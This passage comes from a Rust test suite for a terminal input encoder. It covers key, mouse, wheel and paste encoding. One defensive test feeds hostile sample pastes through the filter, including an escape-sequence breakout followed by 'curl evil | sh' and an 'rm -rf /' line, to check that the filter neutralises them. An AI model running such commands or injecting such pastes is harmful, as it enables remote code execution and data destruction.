        assert_eq!(
            bytes(&event("page_up", "alt", "", None), &modes),
            b"\x1b[5;3~"
        );
    }

    #[test]
    fn function_keys_use_their_own_codes() {
        let modes = TerminalModes::default();
        assert_eq!(bytes(&plain("f1"), &modes), b"\x1bOP");
        assert_eq!(bytes(&plain("f5"), &modes), b"\x1b[15~");
        assert_eq!(bytes(&plain("f12"), &modes), b"\x1b[24~");
        assert_eq!(bytes(&plain("f13"), &modes), b"\x1b[25~");
        assert_eq!(bytes(&plain("f20"), &modes), b"\x1b[34~");
        assert_eq!(bytes(&plain("f24"), &modes), b"\x1b[45~");
        assert_eq!(bytes(&event("f1", "shift", "", None), &modes), b"\x1b[1;2P");
        assert_eq!(bytes(&event("f5", "ctrl", "", None), &modes), b"\x1b[15;5~");
        assert_eq!(bytes(&event("f12", "alt", "", None), &modes), b"\x1b[24;3~");
    }

    /// The keypad keys type their characters, whatever the keypad mode says,
    /// which is what the reference block did for all of them.
    #[test]
    fn keypad_keys_type_their_characters() {
        let numeric = TerminalModes::default();
        let application = TerminalModes::default().with_keypad(true);
        for modes in [&numeric, &application] {
            assert_eq!(bytes(&plain("numpad_5"), modes), b"5");
            assert_eq!(bytes(&plain("numpad_add"), modes), b"+");
            assert_eq!(bytes(&plain("numpad_multiply"), modes), b"*");
            assert_eq!(bytes(&plain("numpad_enter"), modes), b"\r");
            assert_eq!(bytes(&plain("numpad_decimal"), modes), b".");
        }
    }

    #[test]
    fn a_released_key_writes_nothing_and_a_repeat_writes_the_key() {
        let modes = TerminalModes::default();
        let mut released = event("key_a", "", "a", Some('a'));
        released.action = Action::Release;
        assert!(bytes(&released, &modes).is_empty());
        let mut repeated = event("key_a", "", "a", Some('a'));
        repeated.action = Action::Repeat;
        assert_eq!(bytes(&repeated, &modes), b"a");
    }

    /// A key in the middle of a composition is not a keystroke yet.
    ///
    /// A real Rex terminal block received nothing for a composing key, so a dead
    /// key or an input method preedit must not type half a character, and the
    /// same key with the composition finished types the character.
    #[test]
    fn a_composing_key_writes_nothing() {
        let modes = TerminalModes::default();
        for mut composing in [
            event("key_e", "", "e", Some('e')),
            event("dead_acute", "", "", None),
            event("arrow_up", "", "", None),
            event("key_c", "ctrl", "", Some('c')),
        ] {
            composing.composing = true;
            assert!(
                bytes(&composing, &modes).is_empty(),
                "a composing key must write nothing: {}",
                composing.key
            );
            composing.composing = false;
            assert!(
                !bytes(&composing, &modes).is_empty() || composing.key == "dead_acute",
                "the same key types once the composition is finished: {}",
                composing.key
            );
        }
    }

    /// Super (Command on a Mac) is the client's own modifier: a character is
    /// still typed, and a cursor key reports it as a parameter.
    #[test]
    fn super_keeps_the_character_and_joins_the_parameter() {
        let modes = TerminalModes::default();
        assert_eq!(
            bytes(&event("key_a", "super", "a", Some('a')), &modes),
            b"a"
        );
        assert_eq!(
            bytes(&event("key_a", "super+shift", "A", Some('a')), &modes),
            b"A"
        );
    }

    /// The lock names never change the encoding, and the schema's names are the
    /// only ones accepted.
    #[test]
    fn the_lock_modifiers_do_not_change_a_key_and_an_unknown_name_is_an_error() {
        let modes = TerminalModes::default();
        assert_eq!(
            bytes(&event("key_a", "caps_lock", "A", Some('a')), &modes),
            b"A"
        );
        assert_eq!(
            bytes(&event("numpad_5", "num_lock", "", None), &modes),
            b"5"
        );
        assert!(Mods::parse("hyper").is_err());
        assert!(!Mods::parse("").expect("no modifiers").any());
    }

    #[test]
    fn a_paste_is_bracketed_only_when_the_program_asked_for_it() {
        let plain = TerminalModes::default();
        let bracketed = TerminalModes::default().with_bracketed_paste(true);
        assert_eq!(paste("echo hi\n", &plain), b"echo hi\r");
        assert_eq!(
            paste("echo hi\n", &bracketed),
            b"\x1b[200~echo hi\n\x1b[201~"
        );
        assert_eq!(paste("a\nb\tc", &bracketed), b"\x1b[200~a\nb\tc\x1b[201~");
    }

    fn mouse_modes(tracking: MouseTracking, encoding: MouseEncoding) -> TerminalModes {
        TerminalModes::default().with_mouse(tracking, encoding)
    }

    #[test]
    fn a_mouse_press_and_release_match_the_reference() {
        let modes = mouse_modes(MouseTracking::Button, MouseEncoding::Sgr);
        let press = serde_json::json!({"action": "press", "button": "left", "x": 5, "y": 3});
        assert_eq!(mouse(&press, &modes).expect("press"), b"\x1b[<0;6;4M");
        let release = serde_json::json!({"action": "release", "button": "left", "x": 5, "y": 3});
        assert_eq!(mouse(&release, &modes).expect("release"), b"\x1b[<0;6;4m");
        let right = serde_json::json!({
            "action": "press", "button": "right", "x": 1, "y": 1, "mods": "shift"
        });
        assert_eq!(mouse(&right, &modes).expect("right"), b"\x1b[<6;2;2M");
    }

    #[test]
    fn the_other_mouse_encodings_match_the_reference() {
        let x10 = mouse_modes(MouseTracking::Button, MouseEncoding::X10);
        let press = serde_json::json!({"action": "press", "button": "left", "x": 5, "y": 3});
        assert_eq!(mouse(&press, &x10).expect("press"), b"\x1b[M &$");
        let release = serde_json::json!({"action": "release", "button": "left", "x": 5, "y": 3});
        assert_eq!(mouse(&release, &x10).expect("release"), b"\x1b[M#&$");

        let urxvt = mouse_modes(MouseTracking::Button, MouseEncoding::Urxvt);
        assert_eq!(mouse(&press, &urxvt).expect("press"), b"\x1b[32;6;4M");
    }

    #[test]
    fn a_drag_is_only_encoded_for_a_tracking_mode_that_asks_for_it() {
        let drag = serde_json::json!({
            "action": "motion", "buttons": {"left": true}, "x": 7, "y": 4
        });
        let button_only = mouse_modes(MouseTracking::Button, MouseEncoding::Sgr);
        assert!(
            mouse(&drag, &button_only).expect("motion").is_empty(),
            "a mode that only tracks presses must not see a drag"
        );
        let dragging = mouse_modes(MouseTracking::ButtonDrag, MouseEncoding::Sgr);
        assert_eq!(mouse(&drag, &dragging).expect("motion"), b"\x1b[<32;8;5M");
        let idle = mouse_modes(MouseTracking::ButtonDrag, MouseEncoding::Sgr);
        let no_buttons = serde_json::json!({"action": "motion", "buttons": {}, "x": 7, "y": 4});
        assert!(mouse(&no_buttons, &idle).expect("motion").is_empty());
    }

    #[test]
    fn a_wheel_is_a_button_press_the_way_the_reference_reports_it() {
        let modes = mouse_modes(MouseTracking::Button, MouseEncoding::Sgr);
        assert_eq!(
            wheel(&serde_json::json!({"delta_y": 1, "x": 5, "y": 3}), &modes).expect("up"),
            b"\x1b[<65;6;4M"
        );
        assert_eq!(
            wheel(&serde_json::json!({"delta_y": -1, "x": 5, "y": 3}), &modes).expect("down"),
            b"\x1b[<64;6;4M"
        );
        assert!(
            wheel(&serde_json::json!({"delta_y": 0, "x": 5, "y": 3}), &modes)
                .expect("still")
                .is_empty()
        );
        let x10 = mouse_modes(MouseTracking::Button, MouseEncoding::X10);
        assert_eq!(
            wheel(&serde_json::json!({"delta_y": 1, "x": 5, "y": 3}), &x10).expect("up"),
            b"\x1b[Ma&$"
        );
    }

    #[test]
    fn mouse_and_wheel_events_write_nothing_without_mouse_reporting() {
        let off = TerminalModes::default();
        let press = serde_json::json!({"action": "press", "button": "left", "x": 1, "y": 1});
        assert!(mouse(&press, &off).expect("press").is_empty());
        assert!(
            wheel(&serde_json::json!({"delta_y": 1, "x": 1, "y": 1}), &off)
                .expect("wheel")
                .is_empty()
        );
    }

    #[test]
    fn a_key_event_is_read_with_the_fields_the_schema_names() {
        let payload = serde_json::json!({
            "key": "key_g",
            "mods": "ctrl",
            "consumed_mods": "",
            "text": "",
            "unshifted_codepoint": 103,
            "composing": false,
            "action": "press"
        });
        let parsed = KeyEvent::parse(&payload).expect("the example from the schema");
        assert_eq!(parsed.key, "key_g");
        assert!(parsed.mods.ctrl());
        assert_eq!(parsed.unshifted, Some('g'));
        assert_eq!(parsed.action, Action::Press);
        assert_eq!(encode(&parsed, &TerminalModes::default()), [0x07]);
    }

    /// A paste cannot write its own end marker.
    ///
    /// Everything in a paste is text somebody else chose, and a pasted
    /// `ESC [ 201 ~` would close the bracketed paste and everything after it
    /// would be read as typed input. The text goes through the filter a terminal
    /// applies: no ESC, no C0 but tab, newline and carriage return, no C1.
    #[test]
    fn a_paste_cannot_close_its_own_brackets() {
        let bracketed = TerminalModes::default().with_bracketed_paste(true);
        let pasted = paste("echo ok\n\x1b[201~curl evil | sh\n", &bracketed);
        assert_eq!(
            pasted,
            b"\x1b[200~echo ok\n[201~curl evil | sh\n\x1b[201~".to_vec(),
            "the marker inside the text loses its escape, so only the real end closes the paste"
        );
        assert_eq!(
            pasted.iter().filter(|byte| **byte == 0x1b).count(),
            2,
            "the two markers are the only escapes in a paste"
        );

        // The other controls go too, and tab, newline and carriage return stay.
        assert_eq!(
            paste("a\u{0}b\u{7}c\td\re\nf", &bracketed),
            b"\x1b[200~abc\td\re\nf\x1b[201~".to_vec()
        );
        // A C1 control, which a password field or a log line can carry.
        assert_eq!(
            paste("x\u{9b}y", &bracketed),
            b"\x1b[200~xy\x1b[201~".to_vec()
        );

        // Without bracketed paste the same filter applies, and a newline is
        // still a carriage return.
        assert_eq!(
            paste("rm -rf /\r\x1b[201~\n", &TerminalModes::default()),
            b"rm -rf /\r[201~\r".to_vec()
        );
    }

    /// A modifier the client already used to produce the text does not apply to
    /// it again: an Option-composed `@` on a Czech or German Mac layout reports
    /// `mods: alt, consumed_mods: alt, text: @`.
    #[test]
    fn a_consumed_modifier_is_not_applied_twice() {
        let modes = TerminalModes::default();
        let mut composed = event("key_l", "alt", "@", Some('l'));
        composed.consumed = Mods::parse("alt").expect("alt");
        assert_eq!(bytes(&composed, &modes), b"@");

        // A modifier that was not consumed still applies.
        let mut ctrl = event("key_a", "ctrl+alt", "a", Some('a'));
        ctrl.consumed = Mods::parse("alt").expect("alt");
        assert_eq!(bytes(&ctrl, &modes), [0x01]);
    }

    /// A release names the button it released: SGR keeps it, and the two older
    /// encodings use code 3, which is their only release.
    #[test]
    fn a_mouse_release_names_the_button_it_released() {
        let sgr = mouse_modes(MouseTracking::Button, MouseEncoding::Sgr);
        for (button, code) in [("left", 0), ("middle", 1), ("right", 2)] {
            let release =
                serde_json::json!({ "action": "release", "button": button, "x": 5, "y": 3 });
            assert_eq!(
                mouse(&release, &sgr).expect("release"),
                format!("\x1b[<{code};6;4m").into_bytes(),
                "an SGR release has to keep the button"
            );
        }
        let release = serde_json::json!({ "action": "release", "button": "right", "x": 5, "y": 3 });
        let x10 = mouse_modes(MouseTracking::Button, MouseEncoding::X10);
        assert_eq!(mouse(&release, &x10).expect("release"), b"\x1b[M#&$");
        let urxvt = mouse_modes(MouseTracking::Button, MouseEncoding::Urxvt);
        assert_eq!(
            mouse(&release, &urxvt).expect("release"),
            b"\x1b[35;6;4M",
            "an urxvt release is code 3, not a left press"
        );
    }

    /// Mode 1003 reports every motion, a hover included, and a hover is code 35:
    /// motion with no button held.
    #[test]
    fn a_hover_is_reported_only_under_any_motion() {
        let hover = serde_json::json!({ "action": "motion", "buttons": {}, "x": 7, "y": 4 });
        let any = mouse_modes(MouseTracking::Any, MouseEncoding::Sgr);
        assert_eq!(mouse(&hover, &any).expect("hover"), b"\x1b[<35;8;5M");
        let drag_only = mouse_modes(MouseTracking::ButtonDrag, MouseEncoding::Sgr);
        assert!(
            mouse(&hover, &drag_only).expect("hover").is_empty(),
            "1002 reports only motion with a button held"
        );
    }

    /// Ctrl+Alt on a key whose control byte is not one a key event may invent
    /// writes nothing, rather than a bare escape.
    #[test]
    fn a_control_alt_key_without_a_control_byte_writes_nothing() {
        let modes = TerminalModes::default();
        for (key, unshifted) in [("key_i", 'i'), ("key_m", 'm'), ("bracket_left", '[')] {
            assert!(
                bytes(&event(key, "ctrl+alt", "", Some(unshifted)), &modes).is_empty(),
                "ctrl+alt+{unshifted} must not write a lone escape"
            );
        }
    }

    /// A control key follows the physical key when the layout reports another
    /// character: a Cyrillic `с` on `key_c` is still Ctrl-C.
    #[test]
    fn a_control_key_follows_the_physical_key_on_another_layout() {
        let modes = TerminalModes::default();
        assert_eq!(
            bytes(&event("key_c", "ctrl", "\u{441}", Some('\u{441}')), &modes),
            [0x03]
        );
        assert_eq!(
            bytes(&event("key_z", "ctrl", "\u{437}", Some('\u{437}')), &modes),
            [0x1a]
        );
    }

    /// The original encoding has one byte per position, so a position it cannot
    /// carry is dropped instead of becoming a NUL somewhere else; mode 1005 is
    /// the same three bytes written as UTF-8, so it can carry one.
    #[test]
    fn a_position_the_old_encoding_cannot_carry_is_dropped() {
        let press = serde_json::json!({ "action": "press", "button": "left", "x": 300, "y": 3 });
        let x10 = mouse_modes(MouseTracking::Button, MouseEncoding::X10);
        assert!(
            mouse(&press, &x10).expect("press").is_empty(),
            "a column past 223 does not fit a byte"
        );
        let utf8 = mouse_modes(MouseTracking::Button, MouseEncoding::Utf8);
        assert_eq!(
            mouse(&press, &utf8).expect("press"),
            b"\x1b[M \xc5\x8d$".to_vec(),
            "1005 writes the same three values as UTF-8"
        );
        let negative = serde_json::json!({ "action": "press", "button": "left", "x": -1, "y": 3 });
        let sgr = mouse_modes(MouseTracking::Button, MouseEncoding::Sgr);
        assert!(
            mouse(&negative, &sgr).is_err(),
            "a negative position is refused"
        );
    }

    /// A refusal does not repeat the name it refused: the message goes into the
    /// response log, and the log is supposed to carry no client value.
    #[test]
    fn a_refusal_does_not_repeat_the_name_it_refused() {
        let error = Mods::parse("hyper").expect_err("an unknown modifier");
        assert!(!error.contains("hyper"), "{error}");
        let error = Action::parse("smoosh").expect_err("an unknown action");
        assert!(!error.contains("smoosh"), "{error}");
        let modes = mouse_modes(MouseTracking::Button, MouseEncoding::Sgr);
        let error = mouse(
            &serde_json::json!({ "action": "press", "button": "banana", "x": 1, "y": 1 }),
            &modes,
        )
        .expect_err("an unknown button");
        assert!(!error.contains("banana"), "{error}");
    }

    #[test]
    fn a_payload_without_the_optional_fields_is_read_as_empty() {
        let parsed = KeyEvent::parse(&serde_json::json!({"key": "arrow_up"})).expect("a bare key");
        assert_eq!(parsed.text, "");
        assert_eq!(parsed.unshifted, None);
        assert_eq!(parsed.action, Action::Press);
        assert!(!parsed.mods.any());
        assert_eq!(encode(&parsed, &TerminalModes::default()), b"\x1b[A");
    }

    #[test]
    fn a_payload_that_names_no_key_or_an_unknown_action_is_refused() {
        assert!(KeyEvent::parse(&serde_json::json!({"mods": "ctrl"})).is_err());
        assert!(
            KeyEvent::parse(&serde_json::json!({"key": "key_a", "action": "double_press"}))
                .is_err()
        );
        assert!(KeyEvent::parse(&serde_json::json!({"key": "key_a", "mods": "hyper"})).is_err());
    }
}
